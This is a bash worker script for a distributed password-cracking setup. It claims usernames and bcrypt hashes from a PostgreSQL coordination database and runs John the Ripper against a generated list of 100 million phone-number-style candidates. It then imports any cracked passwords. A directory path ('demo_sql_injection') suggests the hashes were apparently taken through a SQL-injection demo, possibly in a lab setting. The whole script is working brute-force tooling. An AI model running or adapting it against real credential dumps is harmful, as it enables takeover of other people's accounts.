#!/bin/bash
# John the Ripper fallback for systems without GPUs
DB_HOST="localhost"
DB_PORT="5432"
DB_USER="bf_admin"
DB_PASS="CHANGE_ME_SECURE_PASSWORD"
DB_NAME="brute_force_db"
WORKER_ID="john_$(hostname)_$$"

# Claim a user for work
claim_result=$(psql -h "$DB_HOST" -p "$DB_PORT" -U "$DB_USER" -d "$DB_NAME" -t -c \
    "SELECT * FROM claim_user_for_work('$WORKER_ID', 'hashcat');")

if [ -z "$claim_result" ]; then
    echo "No users available to crack. All cracked or in progress."
    exit 0
fi

USER_ID=$(echo "$claim_result" | awk -F '|' '{print $1}' | xargs)
USERNAME=$(echo "$claim_result" | awk -F '|' '{print $2}' | xargs)
PASSWORD_HASHED=$(echo "$claim_result" | awk -F '|' '{print $3}' | xargs)

echo "[*] Claimed user: $USERNAME (ID: $USER_ID)"
echo "[*] Worker: $WORKER_ID"

# Export hash to John format
JOHN_FILE="/tmp/john_${USER_ID}.txt"
echo "$USERNAME:$PASSWORD_HASHED" > "$JOHN_FILE"

# Start heartbeat in background
keep_heartbeat() {
    while true; do
        psql -h "$DB_HOST" -p "$DB_PORT" -U "$DB_USER" -d "$DB_NAME" -c \
            "SELECT update_work_heartbeat($USER_ID, '$WORKER_ID');" > /dev/null 2>&1
        sleep 30
    done
}

keep_heartbeat &
HEARTBEAT_PID=$!

# Trap to ensure cleanup
trap "kill $HEARTBEAT_PID 2>/dev/null; psql -h '$DB_HOST' -p '$DB_PORT' -U '$DB_USER' -d '$DB_NAME' -c \"SELECT release_user_work($USER_ID, '$WORKER_ID');\"; exit" INT TERM EXIT

# Generate password list and run John
echo "[*] Starting John the Ripper attack..."
python3 -c "print(''.join(f'09{i:08d}\n' for i in range(100_000_000)))" | \
    john --wordlist=/dev/stdin --format=bcrypt "$JOHN_FILE"

# Show results
john --show "$JOHN_FILE" > "/tmp/john_cracked_${USER_ID}.txt"

# Stop heartbeat
kill $HEARTBEAT_PID 2>/dev/null

# Import results if crack was successful
if [ -s "/tmp/john_cracked_${USER_ID}.txt" ]; then
    python3 /root/demo_sql_injection/import_john_results.py "/tmp/john_cracked_${USER_ID}.txt" "$WORKER_ID" "$USER_ID"
fi

# Release user work
psql -h "$DB_HOST" -p "$DB_PORT" -U "$DB_USER" -d "$DB_NAME" -c \
    "SELECT release_user_work($USER_ID, '$WORKER_ID');" > /dev/null

trap - INT TERM EXIT
echo "[*] Done."
